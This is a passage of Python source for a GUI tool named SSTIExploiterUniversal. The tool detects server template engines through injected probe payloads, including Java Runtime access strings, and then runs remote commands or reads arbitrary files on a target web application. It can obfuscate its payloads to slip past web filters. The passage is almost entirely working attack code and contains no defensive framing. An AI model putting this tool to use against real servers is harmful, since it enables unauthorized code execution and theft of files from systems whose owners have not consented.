            ("${7*7}", "49", ["FreeMarker", "Mako", "Groovy", "SpEL"]),
            ("<%= 7*7 %>", "49", ["ERB", "EJS", "UnderscoreJS"]),
            ("{{this}}", "[object Object]", ["HandlebarsJS"]),
            ("{{= _.VERSION }}", "4.", ["Lodash"]),
            ("<?= 7*7 ?>", "49", ["Plates"]),
            ("@(1+2)", "3", ["ASP.NET Razor"]),
            ("{$smarty.version}", "3.", ["Smarty"]),
            ("#set($X='test')$X", "test", ["Velocity"]),
            ("7*7", "49", ["OGNL"]),
            ("{{ '7'|add:'7' }}", "77", ["Django"]),
            ("#{ 7*7 }", "49", ["HAML", "PugJS"]),
            ("{{ config() }}", "Array", ["Blade"]),
        ]

        detected_syntax = []
        post_data = self.post_entry.get().strip()
        obfuscate_method = self.obfuscate_var.get()

        for test_payload, expected, candidates in syntax_payloads:
            if obfuscate_method != "none":
                test_payload = self.obfuscate_payload(test_payload, obfuscate_method)

            self.log(f"Testing syntax: {test_payload[:80]}...", "INFO")

            if post_data:
                method = "POST"
                if '{PAYLOAD}' in post_data:
                    payload_to_send = post_data.replace('{PAYLOAD}', test_payload)
                else:
                    payload_to_send = f"{post_data}&{param}={test_payload}"
                self.log(f"Using POST with: {payload_to_send[:80]}...", "INFO")
            else:
                method = "GET"
                payload_to_send = f"{param}={test_payload}"

            resp = self.send_request(base_url, payload_to_send, cookies, method=method)

            if not resp or resp.status_code not in [200, 302, 301]:
                continue

            if test_payload in resp.text:
                self.log(f"⚠️ Syntax echoed as raw string!", "WARNING")
                continue

            if expected and expected in resp.text:
                self.log(f"✅ Syntax works! Found {expected}", "SUCCESS")
                detected_syntax.append((candidates, test_payload))
            elif not expected and len(resp.text) > 10:
                self.log(f"✅ Syntax works! (non-empty response)", "SUCCESS")
                detected_syntax.append((candidates, test_payload))

        if not detected_syntax:
            self.log("❌ No syntax detected! Trying Jinja2 as default...", "WARNING")
            return "Jinja2 (Python)"

        self.log("=" * 60, "INFO")
        self.log("🔍 Running deep detection with exploration payloads...", "INFO")

        exploration_payloads = {
            "Jinja2": "{{ self.__class__ }}",
            "Twig": "{{ _self.env }}",
            "Tornado": "{{ handler.application.settings }}",
            "Nunjucks": "{{ range.constructor }}",
            "Django": "{{ settings }}",
            "Mako": "${self.__init__.__globals__}",
            "FreeMarker": "${.main}",
            "Velocity": "$context",
            "Groovy": "${this.class}",
            "SpEL": "${T(java.lang.Runtime).getRuntime()}",
            "OGNL": "@java.lang.Runtime@getRuntime()",
            "Pebble": "{{ variable.getClass() }}",
            "Jinjava": "{{ request.context }}",
            "ERB": "<%= self.class %>",
            "HAML": "#{ self.class }",
            "EJS": "<%= typeof global %>",
            "UnderscoreJS": "<%= _.VERSION %>",
            "HandlebarsJS": "{{this}}",
            "Lodash": "{{= _.VERSION }}",
            "PugJS": "#{ typeof global }",
            "Smarty": "{$smarty.version}",
            "Blade": "{{ config() }}",
            "Plates": "<?= get_class($this) ?>",
            "ASP.NET Razor": "@{ var x = 1+2; @x }",
        }

        possible_engines = []
        for candidates, _ in detected_syntax:
            possible_engines.extend(candidates)

        possible_engines = list(set(possible_engines))
        confirmed_engines = []

        for engine_name in possible_engines:
            if engine_name not in exploration_payloads:
                continue

            test_payload = exploration_payloads[engine_name]

            if obfuscate_method != "none":
                test_payload = self.obfuscate_payload(test_payload, obfuscate_method, engine_name)

            self.log(f"Deep testing {engine_name} with: {test_payload[:80]}...", "INFO")

            if post_data:
                method = "POST"
                if '{PAYLOAD}' in post_data:
                    payload_to_send = post_data.replace('{PAYLOAD}', test_payload)
                else:
                    payload_to_send = f"{post_data}&{param}={test_payload}"
                self.log(f"Using POST with: {payload_to_send[:80]}...", "INFO")
            else:
                method = "GET"
                payload_to_send = f"{param}={test_payload}"

            resp = self.send_request(base_url, payload_to_send, cookies, method=method)

            if not resp or resp.status_code not in [200, 302, 301]:
                continue

            if test_payload in resp.text:
                self.log(f"⚠️ {engine_name}: Raw payload echoed!", "WARNING")
                continue

            is_confirmed = False

            if engine_name == "ERB" and "Object" in resp.text:
                is_confirmed = True
            elif engine_name == "HAML" and "Object" in resp.text:
                is_confirmed = True
            elif engine_name == "EJS" and "object" in resp.text.lower():
                is_confirmed = True
            elif engine_name == "PugJS" and "object" in resp.text.lower():
                is_confirmed = True
            elif engine_name == "UnderscoreJS" and ("1." in resp.text or "VERSION" in resp.text):
                is_confirmed = True
            elif engine_name == "Lodash" and "4." in resp.text:
                is_confirmed = True
            elif engine_name == "Smarty" and "3." in resp.text:
                is_confirmed = True
            elif engine_name == "ASP.NET Razor" and "3" in resp.text:
                is_confirmed = True
            elif len(resp.text) > 20:
                is_confirmed = True

            if is_confirmed:
                confirmed_engines.append(engine_name)
                self.log(f"✅ {engine_name} confirmed!", "SUCCESS")

        if not confirmed_engines:
            self.log("❌ No engine confirmed. Trying Jinja2 as default...", "WARNING")
            return "Jinja2 (Python)"

        if len(confirmed_engines) == 1:
            full_name = self._get_full_engine_name(confirmed_engines[0])
            self.log(f"🎯 Selected: {full_name}", "FOUND")
            return full_name

        self.log("=" * 60, "WARNING")
        full_names = [self._get_full_engine_name(e) for e in confirmed_engines]
        self.log(f"⚠️ Multiple engines detected: {', '.join(full_names)}", "WARNING")
        self.log("📋 Please select one manually:", "INFO")

        for i, engine in enumerate(confirmed_engines, 1):
            self.log(f"   {i}. {self._get_full_engine_name(engine)}", "INFO")

        selected = self.show_engine_selection_dialog(confirmed_engines)

        if selected:
            full_name = self._get_full_engine_name(selected)
            self.log(f"🎯 User selected: {full_name}", "FOUND")
            return full_name

        default = self._get_full_engine_name(confirmed_engines[0])
        self.log(f"⚠️ No selection made. Using first engine: {default}", "WARNING")
        return default

    def show_engine_selection_dialog(self, engines):
        dialog = tk.Toplevel(self.root)
        dialog.title("Select Template Engine")
        dialog.geometry("400x350")
        dialog.configure(bg=self.bg_color)

        dialog.resizable(False, False)

        tk.Label(dialog, text="Multiple engines detected!\nPlease select one:",
                 font=("Courier New", 12), fg=self.fg_color, bg=self.bg_color).pack(pady=10)

        var = tk.StringVar(value=engines[0])

        for engine in engines:
            full_name = self._get_full_engine_name(engine)
            rb = tk.Radiobutton(dialog, text=full_name, variable=var, value=engine,
                                font=("Courier New", 10), fg=self.fg_color, bg=self.bg_color,
                                selectcolor=self.bg_color, activebackground=self.bg_color,
                                activeforeground=self.fg_color)
            rb.pack(anchor="w", padx=20, pady=2)

        def on_select():
            dialog.destroy()

        def on_cancel():
            var.set("")
            dialog.destroy()

        btn_frame = tk.Frame(dialog, bg=self.bg_color)
        btn_frame.pack(pady=15)

        tk.Button(btn_frame, text="Select", command=on_select,
                  font=("Courier New", 10, "bold"), fg=self.bg_color, bg=self.fg_color,
                  activebackground=self.accent_color, activeforeground=self.bg_color,
                  relief="flat", padx=20, pady=5, cursor="hand2").pack(side=tk.LEFT, padx=5)

        tk.Button(btn_frame, text="Cancel", command=on_cancel,
                  font=("Courier New", 10, "bold"), fg=self.bg_color, bg=self.error_red,
                  activebackground="#ff3355", activeforeground=self.bg_color,
                  relief="flat", padx=20, pady=5, cursor="hand2").pack(side=tk.LEFT, padx=5)

        self.root.wait_window(dialog)
        return var.get()

    # ==========  RCE ==========
    def execute_rce(self, base_url, cookies, param, engine_name, command):
        if engine_name not in self.payloads:
            self.log(f"❌ Engine {engine_name} not supported!", "ERROR")
            return None

        data = self.payloads[engine_name]
        possible_payloads = []

        for key in data:
            if key.startswith("rce"):
                possible_payloads.append(data[key])

        if not possible_payloads:
            self.log(f"❌ No RCE payload for {engine_name}", "ERROR")
            return None

        post_data = self.post_entry.get().strip()
        obfuscate_method = self.obfuscate_var.get()

        for payload_template in possible_payloads:
            try:
                rce_payload = payload_template.replace('{cmd}', command)

                if obfuscate_method != "none" and not key.startswith("rce_waf"):
                    rce_payload = self.obfuscate_payload(rce_payload, obfuscate_method, engine_name)

                self.log(f"Executing: {rce_payload[:80]}...", "CMD")

                if post_data:
                    method = "POST"
                    if '{PAYLOAD}' in post_data:
                        payload_to_send = post_data.replace('{PAYLOAD}', rce_payload)
                    else:
                        payload_to_send = f"{post_data}&{param}={rce_payload}"
                    self.log(f"Using POST with: {payload_to_send[:80]}...", "INFO")
                else:
                    method = "GET"
                    payload_to_send = f"{param}={rce_payload}"

                resp = self.send_request(base_url, payload_to_send, cookies, method=method)

                if resp and resp.status_code in [200, 302, 301]:
                    content = resp.text.strip()
                    if content:
                        decoded = self.decode_ascii_if_needed(content)
                        self.log(f"✅ Output:\n{decoded[:500]}", "SUCCESS")
                        return decoded
                    else:
                        self.log("⚠️ No output", "WARNING")
                        return "Command executed (no output)"
            except Exception as e:
                self.log(f"⚠️ Payload failed: {str(e)[:50]}", "WARNING")
                continue

        return None

    def read_file(self, base_url, cookies, param, engine_name, file_path):
        if engine_name not in self.payloads:
            self.log(f"❌ Engine {engine_name} not supported!", "ERROR")
            return None

        data = self.payloads[engine_name]
        possible_payloads = []

        for key in data:
            if key.startswith("read"):
                possible_payloads.append(data[key])

        if not possible_payloads:
            self.log(f"❌ No Read payload for {engine_name}", "ERROR")
            return None

        post_data = self.post_entry.get().strip()
        obfuscate_method = self.obfuscate_var.get()

        for payload_template in possible_payloads:
            try:
                read_payload = payload_template.replace('{file}', file_path)

                if obfuscate_method != "none":
                    read_payload = self.obfuscate_payload(read_payload, obfuscate_method, engine_name)

                self.log(f"Reading: {read_payload[:80]}...", "INFO")

                if post_data:
                    method = "POST"
                    if '{PAYLOAD}' in post_data:
                        payload_to_send = post_data.replace('{PAYLOAD}', read_payload)
                    else:
                        payload_to_send = f"{post_data}&{param}={read_payload}"
                    self.log(f"Using POST with: {payload_to_send[:80]}...", "INFO")
                else:
                    method = "GET"
                    payload_to_send = f"{param}={read_payload}"

                resp = self.send_request(base_url, payload_to_send, cookies, method=method)

                if resp and resp.status_code in [200, 302, 301]:
                    content = resp.text.strip()
                    if content and len(content) > 3:
                        decoded = self.decode_ascii_if_needed(content)
                        self.log(f"✅ Content:\n{decoded[:500]}", "SUCCESS")
                        return decoded
                    else:
                        self.log("⚠️ File empty or not found", "WARNING")
                        return None
            except Exception as e:
                self.log(f"⚠️ Payload failed: {str(e)[:50]}", "WARNING")
                continue

        return None

    def start_rce(self):
        if self.is_running:
            return
        self.is_running = True
        self.rce_btn.config(state=tk.DISABLED)
        self.read_btn.config(state=tk.DISABLED)
        self.detect_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.output_area.delete(1.0, tk.END)
        threading.Thread(target=self.rce_thread, daemon=True).start()

    def rce_thread(self):
        try:
            base_url = self.url_entry.get().strip()
            cookie_str = self.cookie_entry.get().strip()
            param = self.param_entry.get().strip()
            command = self.cmd_entry.get().strip()

            if not base_url or not cookie_str or not param or not command:
                messagebox.showerror("Error", "Pls INPUT URL")
                return

            cookies = {}
            for item in cookie_str.split(';'):
                item = item.strip()
                if '=' in item:
                    key, val = item.split('=', 1)
                    cookies[key] = val

            self.log(f"Target: {base_url}", "INFO")
            self.log(f"Parameter: {param}", "INFO")
            self.log(f"Command: {command}", "CMD")

            if not self.detected_engine:
                self.detected_engine = self.detect_engine(base_url, cookies, param)

            result = self.execute_rce(base_url, cookies, param, self.detected_engine, command)

            if result:
                self.log("=" * 60, "INFO")
                self.log("🎯 RCE RESULT:", "SUCCESS")
                self.log(f"📝 {result}", "SUCCESS")
                messagebox.showinfo("RCE Result", f"Command output:\n{result}")
            else:
                self.log("❌ RCE failed. Trying all engines...", "ERROR")
                for engine in self.payloads.keys():
                    res = self.execute_rce(base_url, cookies, param, engine, command)
                    if res:
                        self.detected_engine = engine
                        messagebox.showinfo("RCE Result", f"Command output:\n{res}")
                        break

        except Exception as e:
            self.log(f"❌ Error: {str(e)}", "ERROR")
        finally:
            self.is_running = False
            self.rce_btn.config(state=tk.NORMAL)
            self.read_btn.config(state=tk.NORMAL)
            self.detect_btn.config(state=tk.NORMAL)
            self.stop_btn.config(state=tk.DISABLED)

    def start_read_file(self):
        if self.is_running:
            return
        self.is_running = True
        self.rce_btn.config(state=tk.DISABLED)
        self.read_btn.config(state=tk.DISABLED)
        self.detect_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.output_area.delete(1.0, tk.END)
        threading.Thread(target=self.read_thread, daemon=True).start()

    def read_thread(self):
        try:
            base_url = self.url_entry.get().strip()
            cookie_str = self.cookie_entry.get().strip()
            param = self.param_entry.get().strip()
            file_path = self.cmd_entry.get().strip()

            if not base_url or not cookie_str or not param or not file_path:
                messagebox.showerror("Error", "Pls INPUT URL")
                return

            cookies = {}
            for item in cookie_str.split(';'):
                item = item.strip()
                if '=' in item:
                    key, val = item.split('=', 1)
                    cookies[key] = val

            self.log(f"Target: {base_url}", "INFO")
            self.log(f"Parameter: {param}", "INFO")
            self.log(f"File: {file_path}", "INFO")

            if not self.detected_engine:
                self.detected_engine = self.detect_engine(base_url, cookies, param)

            result = self.read_file(base_url, cookies, param, self.detected_engine, file_path)

            if result:
                self.log("=" * 60, "INFO")
                self.log("🎯 FILE CONTENT:", "SUCCESS")
                self.log(f"📝 {result}", "SUCCESS")
                messagebox.showinfo("File Content", f"File content:\n{result}")
            else:
                self.log("❌ Read failed. Trying all engines...", "ERROR")
                for engine in self.payloads.keys():
                    res = self.read_file(base_url, cookies, param, engine, file_path)
                    if res:
                        self.detected_engine = engine
                        messagebox.showinfo("File Content", f"File content:\n{res}")
                        break

        except Exception as e:
            self.log(f"❌ Error: {str(e)}", "ERROR")
        finally:
            self.is_running = False
            self.rce_btn.config(state=tk.NORMAL)
            self.read_btn.config(state=tk.NORMAL)
            self.detect_btn.config(state=tk.NORMAL)
            self.stop_btn.config(state=tk.DISABLED)

    def start_detect(self):
        if self.is_running:
            return
        self.is_running = True
        self.detect_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.output_area.delete(1.0, tk.END)
        threading.Thread(target=self.detect_thread, daemon=True).start()

    def detect_thread(self):
        try:
            base_url = self.url_entry.get().strip()
            cookie_str = self.cookie_entry.get().strip()
            param = self.param_entry.get().strip()

            if not base_url or not cookie_str or not param:
                messagebox.showerror("Error", "ERROR FIELD")
                return

            cookies = {}
            for item in cookie_str.split(';'):
                item = item.strip()
                if '=' in item:
                    key, val = item.split('=', 1)
                    cookies[key] = val

            self.detected_engine = self.detect_engine(base_url, cookies, param)
            self.log(f"✅ Detected: {self.detected_engine}", "FOUND")
            messagebox.showinfo("Engine Detection", f"Detected: {self.detected_engine}")

        except Exception as e:
            self.log(f"❌ Error: {str(e)}", "ERROR")
        finally:
            self.is_running = False
            self.detect_btn.config(state=tk.NORMAL)
            self.stop_btn.config(state=tk.DISABLED)

    def stop_exploit(self):
        self.is_running = False
        self.log("⏹️ Stopped by user", "WARNING")
        self.rce_btn.config(state=tk.NORMAL)
        self.read_btn.config(state=tk.NORMAL)
        self.detect_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)


# ===================== RUN =====================
if __name__ == "__main__":
    root = tk.Tk()
    app = SSTIExploiterUniversal(root)
    root.mainloop()